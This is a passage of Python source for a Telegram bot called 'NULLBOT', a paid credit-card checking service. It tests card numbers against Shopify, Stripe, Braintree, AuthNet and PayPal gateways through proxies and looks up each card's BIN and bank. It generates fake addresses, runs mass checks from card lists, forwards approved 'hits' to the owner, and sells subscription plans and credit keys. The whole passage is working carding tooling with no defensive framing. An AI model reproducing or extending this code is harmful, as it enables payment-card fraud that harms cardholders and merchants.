        res = process_payment(INTERNAL_GATE_MAP.get(cmd, cmd), ccs[0], cid, site, proxy=proxy)
        
        b = process_tool("CHECK", ccs[0][:6]).get('data', {})
        status = res.get('status','DECLINED').upper()
        icon = '✅' if status in ['CHARGED', 'APPROVED', 'SUCCESS'] else '❌'
        needs_site = True if cmd in ['sh', 'autoau'] else False
        site_str = f"<b>[•] Site-</b> <code>{site}</code>\n" if needs_site else ""
        
        op = f"""[#<b>{GATE_NAMES.get(cmd, cmd.upper()).replace(' ','_')}</b>] | 𝐍𝐔𝐋𝐋𝐁𝐎𝐓 ✦
━━━━━━━━━━━━━━━
<b>[•] Card-</b> <code>{ccs[0]}</code>
{site_str}<b>[•] Status-</b> {status} {icon}
<b>[•] Response-</b> {html.escape(res.get('msg','N/A'))}
━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━
<b>[+] Bin:</b> <code>{ccs[0][:6]}</code>
<b>[+] Info:</b> {b.get('brand','N/A')} - {b.get('type','N/A')}
<b>[+] Bank:</b> {b.get('bank','N/A')}
<b>[+] Country:</b> {b.get('country','N/A')}
━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━ ━
<b>[ﾒ] Checked By:</b> {get_user_link(uid, fname)} [{rank}]\n<b>[ﾒ] Proxy:</b> <code>{proxy or 'System IP'}</code>"""
        
        bot.edit_message_text(op, cid, wait.message_id, parse_mode="HTML")
        if OWNER_ID and status in ['CHARGED', 'APPROVED']: 
            try: bot.send_message(OWNER_ID, f"🔥 <b>HIT!</b>\n{op}", parse_mode="HTML")
            except: pass
        deduct_credit(cid)

@bot.callback_query_handler(func=lambda call: True)
def handle_callbacks(call):
    uid_str = str(call.from_user.id); parts = call.data.split(":"); action = parts[0]
    if len(parts) >= 2 and uid_str != parts[1] and not is_admin(call.from_user.id): return bot.answer_callback_query(call.id, "❌ Not your session!", show_alert=True)
    owner_id = parts[1] if len(parts) >= 2 else uid_str
    cid = call.message.chat.id; fname = call.from_user.first_name

    def safe_edit(text, markup=None):
        if call.message.content_type == 'photo':
            try:
                bot.delete_message(cid, call.message.message_id)
                bot.send_message(cid, text, parse_mode="HTML", reply_markup=markup)
            except: pass
        else: bot.edit_message_text(text, cid, call.message.message_id, parse_mode="HTML", reply_markup=markup)

    if action == "m_gates":
        m = types.InlineKeyboardMarkup(row_width=2)
        m.add(types.InlineKeyboardButton("🛍️ Shopify", callback_data=f"h_sh:{owner_id}"), types.InlineKeyboardButton("⚙️ Stripe Auth", callback_data=f"h_au:{owner_id}"))
        m.add(types.InlineKeyboardButton("⚙️ Stripe Auto", callback_data=f"h_autoau:{owner_id}"), types.InlineKeyboardButton("🛡️ AuthNet", callback_data=f"h_ant:{owner_id}"))
        m.add(types.InlineKeyboardButton("💳 Braintree Auth", callback_data=f"h_b3:{owner_id}"), types.InlineKeyboardButton("💰 Braintree Charge", callback_data=f"h_bt:{owner_id}"))
        m.add(types.InlineKeyboardButton("🅿️ PayPal", callback_data=f"h_pp:{owner_id}"), types.InlineKeyboardButton("🔐 VBV Check", callback_data=f"h_vbv:{owner_id}"))
        m.add(types.InlineKeyboardButton("🔙 Back", callback_data=f"m_back:{owner_id}"))
        safe_edit("🚀 <b>GATEWAYS</b>", m)
    
    elif action == "m_tools":
        m = types.InlineKeyboardMarkup(row_width=2).add(types.InlineKeyboardButton("🔍 BIN", callback_data=f"h_bin:{owner_id}"), types.InlineKeyboardButton("🏠 FAKE ADDR", callback_data=f"gen_fake:{owner_id}")).add(types.InlineKeyboardButton("🔑 REDEEM", callback_data=f"menu_redeem:{owner_id}"), types.InlineKeyboardButton("👤 PROFILE", callback_data=f"menu_me:{owner_id}")).add(types.InlineKeyboardButton("📡 PROXY MGR", callback_data=f"menu_pxy:{owner_id}"), types.InlineKeyboardButton("📁 SITE MGR", callback_data=f"menu_site:{owner_id}")).add(types.InlineKeyboardButton("ℹ️ INFO", callback_data=f"menu_info:{owner_id}"), types.InlineKeyboardButton("🔙 Back", callback_data=f"m_back:{owner_id}"))
        safe_edit("🛠️ <b>UTILITY TOOLS</b>", m)
    
    elif action == "m_plans":
        plans_text = """🔥 <b>PREMIUM SUBSCRIPTION PLANS</b> ❤️‍🔥\n\n━━━━━━━━━━━━━━━━━━━\n\n🥇 <b>GOLD PLAN</b>\n⏳ Duration: 7 Days\n🪙 Price: $3\n✨ Basic Access • Starter Features\n\n━━━━━━━━━━━━━━━━━━━\n\n💎 <b>DIAMOND PLAN</b>\n⌛ Duration: 14 Days\n💵 Price: $5\n⚡ Faster Access • Extra Benefits\n\n━━━━━━━━━━━━━━━━━━━\n\n🦸‍♂️ <b>PLATINUM PLAN</b>\n⌛ Duration: 30 Days\n😀 Price: $10\n🚀 Full Access • All Features Unlocked\n\n━━━━━━━━━━━━━━━━━━━"""
        safe_edit(plans_text, types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("🔙 Back", callback_data=f"m_back:{owner_id}")))
    
    elif action == "m_admin":
        safe_edit("👑 <b>ADMIN PANEL</b>\n<code>/gen</code>\n<code>/give [id]</code>\n<code>/stats</code>\n<code>/logs</code>\n<code>/ban [id]</code> | <code>/unban [id]</code>\n<code>/addadmin</code> | <code>/rmadmin</code>", types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("🔙 Back", callback_data=f"m_back:{owner_id}")))
    
    elif action == "m_back":
        p, d = get_chat_data(cid)
        r = get_user_rank(call.from_user.id, p)
        ui = get_welcome_text(call.from_user.id, fname, p, d['credits'], r)
        safe_edit(ui, main_menu(call.from_user.id))
        
    elif action == "gen_fake": bot.send_message(cid, generate_fake_address()); bot.answer_callback_query(call.id, "Generated!")
    
    elif action == "menu_me":
        try: bot.delete_message(cid, call.message.message_id)
        except: pass
        call.message.from_user = call.from_user; call.message.text = f"/me {call.from_user.id}"
        profile_handler(call.message)
        
    elif action == "menu_info": safe_edit("ℹ️ <b>INFO:</b>\nType: <code>/info [userid]</code>", types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("🔙 Back", callback_data=f"m_tools:{owner_id}")))
    elif action == "menu_redeem": safe_edit("🔑 <b>REDEEM:</b>\nType: <code>/redeem NULL-XXXX-XXXX</code>", types.InlineKeyboardMarkup().add(types.InlineKeyboardButton("🔙 Back", callback_data=f"m_tools:{owner_id}")))

    elif action == "mod":
        act = parts[2]; target = parts[3]
        if not is_admin(call.from_user.id): return bot.answer_callback_query(call.id, "❌ Not Admin!", show_alert=True)
        if act == "addc":
            msg = bot.send_message(cid, f"👉 Enter credits to ADD to {target}:")
            bot.register_next_step_handler(msg, lambda m: bot.reply_to(m, "✅ Success" if update_credits(target, m.text, True) else "❌ Failed") or log_action(fname, f"Added {m.text} cr to {target}"))
        elif act == "rmc":
            msg = bot.send_message(cid, f"👉 Enter credits to REMOVE from {target}:")
            bot.register_next_step_handler(msg, lambda m: bot.reply_to(m, "✅ Success" if update_credits(target, m.text, False) else "❌ Failed") or log_action(fname, f"Removed {m.text} cr from {target}"))
        elif act == "days":
            msg = bot.send_message(cid, f"👉 Enter new expiry (Days) for {target}:")
            bot.register_next_step_handler(msg, lambda m: update_chat_plan(target, get_chat_data(target)[0], get_chat_data(target)[1]['credits'], m.text) or bot.reply_to(m, f"✅ Updated to {m.text} days."))
        elif act == "unlim":
            update_chat_plan(target, "PLATINUM", 999999, 3650); log_action(fname, f"Gave Unlim to {target}")
            safe_edit(f"✅ {target} is now UNLIMITED PLATINUM!")
        elif act == "rank":
            m = types.InlineKeyboardMarkup(row_width=2).add(types.InlineKeyboardButton("🥇 Gold", callback_data=f"setrank_gold_{target}"), types.InlineKeyboardButton("💎 Diamond", callback_data=f"setrank_diamond_{target}")).add(types.InlineKeyboardButton("🦸‍♂️ Platinum", callback_data=f"setrank_platinum_{target}"), types.InlineKeyboardButton("🆓 Free", callback_data=f"setrank_free_{target}"))
            safe_edit("👑 <b>Select New Rank:</b>", m)
    elif action.startswith("setrank_"):
        plan_name = action.split("_")[1]; target = parts[2]
        if not is_admin(call.from_user.id): return
        update_chat_plan(target, plan_name, get_chat_data(target)[1]['credits'], 30)
        log_action(fname, f"Changed rank of {target} to {plan_name.upper()}")
        safe_edit(f"✅ Rank updated to {plan_name.upper()}!")

    elif action.startswith("give_"):
        plan_selected = action.split("_")[1]; target_id = parts[1]
        if not is_admin(call.from_user.id): return
        msg = bot.send_message(cid, f"👉 Enter <b>CREDITS</b> to give to {target_id} for {plan_selected.upper()}:", parse_mode="HTML")
        def step1_give(m):
            if not m.text.isdigit(): return bot.reply_to(m, "❌ Invalid.")
            m2 = bot.send_message(cid, f"✅ Credits: {m.text}\n👉 Now send <b>DAYS (Duration)</b>:", parse_mode="HTML")
            bot.register_next_step_handler(m2, lambda d: update_chat_plan(target_id, plan_selected, m.text, d.text) or log_action(fname, f"Gave {plan_selected} to {target_id}") or bot.reply_to(d, f"✅ Authorized!\nID: {target_id}\nPlan: {plan_selected.upper()}\nCredits: {m.text}\nDays: {d.text}"))
        bot.register_next_step_handler(msg, step1_give)

    elif action.startswith("gen_"):
        plan_selected = action.split("_")[1]
        msg = bot.send_message(cid, f"👉 Enter Credits for {plan_selected.upper()}:")
        def step1_gen(m_cred):
            if not m_cred.text.isdigit(): return bot.reply_to(m_cred, "❌ Numbers only.")
            msg_days = bot.send_message(cid, f"✅ Credits: {m_cred.text}\n👉 Now send Days:")
            def step2_gen(d):
                if not d.text.isdigit(): return bot.reply_to(d, "❌ Invalid.")
                k = generate_key(); db = json.load(open(KEYS_FILE, 'r', encoding='utf-8'))
                db[k] = {"plan": plan_selected, "credits": m_cred.text, "days": d.text}
                json.dump(db, open(KEYS_FILE, 'w', encoding='utf-8'), indent=4)
                log_action(fname, f"Generated Key: {plan_selected}")
                bot.reply_to(d, f"🔑 <b>KEY:</b> <code>{k}</code>\nPlan: {plan_selected.upper()}\nCreds: {m_cred.text} | Days: {d.text}", parse_mode="HTML")
            bot.register_next_step_handler(msg_days, step2_gen)
        bot.register_next_step_handler(msg, step1_gen)

    elif action == "stopmass":
        t_id = parts[2]
        if t_id in active_mass_checks:
            del active_mass_checks[t_id]
            bot.answer_callback_query(call.id, "🛑 Stopping...", show_alert=True)
            
    elif action == "menu_pxy":
        m = types.InlineKeyboardMarkup(row_width=2).add(types.InlineKeyboardButton("👀 View Proxies", callback_data=f"view_pxy:{owner_id}"), types.InlineKeyboardButton("🗑️ Clear", callback_data=f"clr_pxy:{owner_id}")).add(types.InlineKeyboardButton("🔙 Back", callback_data=f"m_tools:{owner_id}"))
        safe_edit("📡 <b>Proxy Manager</b>\nUse <code>/proxy ip:port:user:pass</code>", m)
    elif action == "view_pxy":
        p_list = get_proxies(cid)
        bot.send_message(cid, "📡 <b>Saved Proxies:</b>\n" + ("\n".join(p_list) if p_list else "No Proxies Saved!"), parse_mode="HTML")
        bot.answer_callback_query(call.id, "Fetched!")
    elif action == "clr_pxy":
        if os.path.exists(f"PROXIES/{cid}_proxy.txt"): os.remove(f"PROXIES/{cid}_proxy.txt")
        bot.answer_callback_query(call.id, "🗑️ All Cleared!", show_alert=True)

    elif action == "menu_site":
        m = types.InlineKeyboardMarkup(row_width=2).add(types.InlineKeyboardButton("🛍️ Shopify", callback_data=f"v_sh:{owner_id}"), types.InlineKeyboardButton("⚙️ Stripe", callback_data=f"v_au:{owner_id}")).add(types.InlineKeyboardButton("🗑️ Clear", callback_data=f"c_site:{owner_id}"), types.InlineKeyboardButton("🔙 Back", callback_data=f"m_tools:{owner_id}"))
        safe_edit("📁 <b>Site Manager</b>\nUse <code>/shadd</code> or <code>/auadd</code>", m)
    elif action in ["v_sh", "v_au"]:
        prefix = 'shopi' if action == 'v_sh' else 'stripe_woo'
        s_list = open(f"SITES/{cid}_{prefix}_sites.txt", encoding='utf-8').read().splitlines() if os.path.exists(f"SITES/{cid}_{prefix}_sites.txt") else []
        bot.send_message(cid, "📁 <b>Saved Sites:</b>\n" + ("\n".join(s_list) if s_list else "No Sites Saved!"), parse_mode="HTML")
    elif action == "c_site":
        for x in ['shopi', 'stripe_woo']:
            if os.path.exists(f"SITES/{cid}_{x}_sites.txt"): os.remove(f"SITES/{cid}_{x}_sites.txt")
        bot.answer_callback_query(call.id, "🗑️ Cleared!", show_alert=True)

    elif action.startswith("run_"):
        cmd = action.split("_")[1]
        try:
            with open(f"TEMP/{owner_id}_temp.txt", "r", encoding='utf-8') as f: cards = f.read().splitlines()
            plan, data = get_chat_data(cid)
            rank = get_user_rank(owner_id, plan)
            threading.Thread(target=run_mass_logic, args=(message, cmd, cards, cid, call.from_user.id, fname, rank)).start()
            try: bot.delete_message(cid, call.message.message_id)
            except: pass
        except: bot.answer_callback_query(call.id, "❌ Error reading temp file.", show_alert=True)

    elif action.startswith("h_"):
        bot.answer_callback_query(call.id, f"Command: /{action.split('_')[1]} [cc]", show_alert=True)

print("⚡ NULLBOT MASTER LIVE - ALL BUGS FIXED!")
bot.infinity_polling()
